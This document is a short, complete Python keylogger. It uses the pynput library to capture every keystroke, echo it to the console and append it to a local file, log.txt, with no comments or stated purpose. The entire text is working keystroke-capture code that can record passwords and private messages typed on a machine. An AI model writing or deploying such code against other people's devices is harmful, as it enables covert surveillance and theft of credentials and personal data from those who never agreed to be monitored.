from pynput import keyboard

def KeyPress(key):
    print(str(key))
    with open("log.txt", "a") as logkey:
        try:
            char = key.char
            logkey.write(char)
        except:
            logkey.write(f" [{key}] ")

if __name__ == "__main__":
    listener = keyboard.Listener(on_press=KeyPress)
    listener.start()
    input()